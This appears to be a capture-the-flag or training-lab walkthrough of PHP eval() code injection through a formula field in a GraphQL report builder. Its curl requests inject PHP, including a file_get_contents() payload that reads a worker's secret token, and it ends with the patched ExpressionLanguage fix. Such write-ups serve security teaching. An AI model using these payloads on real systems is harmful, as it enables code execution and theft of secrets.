# Walkthrough: Report builder, formulas inside an input object (GQL-05)

**Engine:** PHP `eval()` on PHP 8.3.37 (worker `api-gql-columns`) · **Account:** `marcus.lindqvist` ·
**API:** GraphQL, `http://127.0.0.1:8580/graphql`

## 1. Read the field and its input types

Sign in as `marcus.lindqvist` and copy the key from **My account → API access**. The report designer previews an
unsaved report with `previewReport`, which takes one argument, an input object:

```bash
curl -s http://127.0.0.1:8580/graphql -H 'X-API-Key: <your key from /account>' -H 'Content-Type: application/json' \
  -d '{"query":"{ r: __type(name: \"ReportInput\") { inputFields { name description } } c: __type(name: \"ColumnInput\") { inputFields { name description } } }"}' \
  | jq -c '.data.r.inputFields[], .data.c.inputFields[]'
```

```
{"name":"dataset","description":"invoices or customers (Query.datasets)."}
{"name":"columns","description":"Calculated columns, at most 10."}
{"name":"limit","description":"Rows in the preview, 1 to 25."}
{"name":"label","description":null}
{"name":"formula","description":"Formula calculated for every row. Fields in braces, arithmetic, comparisons, condition ? a : b and the\nfunctions round, min, max and abs, for example round({amount} * 0.2, 2)."}
```

`ReportInput` is `{dataset: String!, columns: [ColumnInput!]!, limit: Int}`. The fields a formula can use:

```bash
curl -s http://127.0.0.1:8580/graphql -H 'X-API-Key: <your key from /account>' -H 'Content-Type: application/json' \
  -d '{"query":"{ datasets { name fields } }"}'
```

```json
{"data":{"datasets":[{"name":"invoices","fields":["invoice_number","customer","issue_date","due_date","status","amount","paid","balance","days_overdue","tax"]},{"name":"customers","fields":["account_number","name","industry","segment","region","credit_limit"]}]}}
```

## 2. A normal preview, with the input object in variables

Write the operation with a typed variable and send the object as JSON:

```bash
curl -s http://127.0.0.1:8580/graphql -H 'X-API-Key: <your key from /account>' -H 'Content-Type: application/json' -d @- <<'EOF'
{"query": "query Preview($input: ReportInput!) { previewReport(input: $input) { columns rows { record values } } }",
 "variables": {"input": {"dataset": "invoices", "limit": 2, "columns": [
   {"label": "VAT", "formula": "round({amount} * 0.2, 2)"},
   {"label": "Action", "formula": "{days_overdue} > 30 ? 'Escalate' : 'Monitor'"}]}}}
EOF
```

```json
{"data":{"previewReport":{"columns":["VAT","Action"],"rows":[{"record":{"invoice_number":"INV-2026-0001","customer":"Thornbury Precision","issue_date":"2025-12-08","due_date":"2026-01-07","status":"paid","amount":23158.08,"paid":23158.08,"balance":0.0,"days_overdue":330,"tax":3859.68},"values":[4631.62,"Escalate"]},{"record":{"invoice_number":"INV-2026-0002","customer":"Ashcombe Hospitality","issue_date":"2025-12-16","due_date":"2026-01-15","status":"paid","amount":10480.92,"paid":10480.92,"balance":0.0,"days_overdue":322,"tax":1746.82},"values":[2096.18,"Escalate"]}]}}}
```

(The same object also works as a literal: `previewReport(input: {dataset: "invoices", columns: [{label: "VAT", formula: "..."}]})`.)

## 3. What language is the formula?

A broken formula gives a parser error, and PHP constants and functions work:

```bash
curl -s http://127.0.0.1:8580/graphql -H 'X-API-Key: <your key from /account>' -H 'Content-Type: application/json' -d @- <<'EOF'
{"query": "query Preview($input: ReportInput!) { previewReport(input: $input) { columns rows { values } } }",
 "variables": {"input": {"dataset": "invoices", "limit": 2, "columns": [{"label": "Broken", "formula": "{amount} *"}]}}}
EOF
```

```json
{"errors":[{"message":"Column 'Broken': syntax error, unexpected token \";\"","locations":[{"line":1,"column":39}],"path":["previewReport"],"extensions":{"code":"INVALID_FORMULA"}}],"data":null}
```

```bash
curl -s http://127.0.0.1:8580/graphql -H 'X-API-Key: <your key from /account>' -H 'Content-Type: application/json' -d @- <<'EOF'
{"query": "query Preview($input: ReportInput!) { previewReport(input: $input) { columns rows { values } } }",
 "variables": {"input": {"dataset": "invoices", "limit": 2, "columns": [
   {"label": "Version", "formula": "PHP_VERSION"}, {"label": "Customer", "formula": "strtoupper({customer})"}]}}}
EOF
```

```json
{"data":{"previewReport":{"columns":["Version","Customer"],"rows":[{"values":["8.3.37","THORNBURY PRECISION"]},{"values":["8.3.37","ASHCOMBE HOSPITALITY"]}]}}}
```

*unexpected token ";"* is PHP's parser: the formula was completed into a PHP statement. `PHP_VERSION` and
`strtoupper()` are not in the documented function list, and they work. The formula is PHP.

## 4. Read the node token

```bash
curl -s http://127.0.0.1:8580/graphql -H 'X-API-Key: <your key from /account>' -H 'Content-Type: application/json' -d @- <<'EOF'
{"query": "query Preview($input: ReportInput!) { previewReport(input: $input) { columns rows { values } } }",
 "variables": {"input": {"dataset": "invoices", "limit": 1, "columns": [
   {"label": "Token", "formula": "file_get_contents('/srv/worker/secrets/node-token')"}]}}}
EOF
```

```json
{"data":{"previewReport":{"columns":["Token"],"rows":[{"values":["0208828b520f83f0d0e77df003f98d56"]}]}}}
```

The lab page reports *The rendering node's private token was read and returned by api.gql.columns*. The token
changes with every reset.

## 5. Why it works

`resolve_preview_report()` checks the dataset, loads its first rows and sends them with the columns to the
calculation service (`api.gql.columns`). `vulnerableCompute()` replaces each `{field}` with the row's value
(`var_export()`, so the values themselves are safe) and runs `eval('return ' . $expression . ';')`. Everything
in the formula around the fields is PHP. Putting the formula inside a list of input objects changes how it is
sent, not what is done with it.

## 6. The fix

Switch to the patched build and repeat steps 3 and 4. Both are refused:

```json
{"errors":[{"message":"Column 'Version': the formula is not valid.","locations":[{"line":1,"column":39}],"path":["previewReport"],"extensions":{"code":"INVALID_FORMULA"}}],"data":null}
{"errors":[{"message":"Column 'Token': the formula is not valid.","locations":[{"line":1,"column":39}],"path":["previewReport"],"extensions":{"code":"INVALID_FORMULA"}}],"data":null}
```

The VAT column from step 2 still gives `4631.62`. `secureCompute()` parses formulas with Symfony
ExpressionLanguage: the dataset's field names are the only variables and `round`, `min`, `max` and `abs` the only
functions, evaluated over the row's scalar values. Nothing is compiled to PHP, so `file_get_contents()` is a
syntax error.
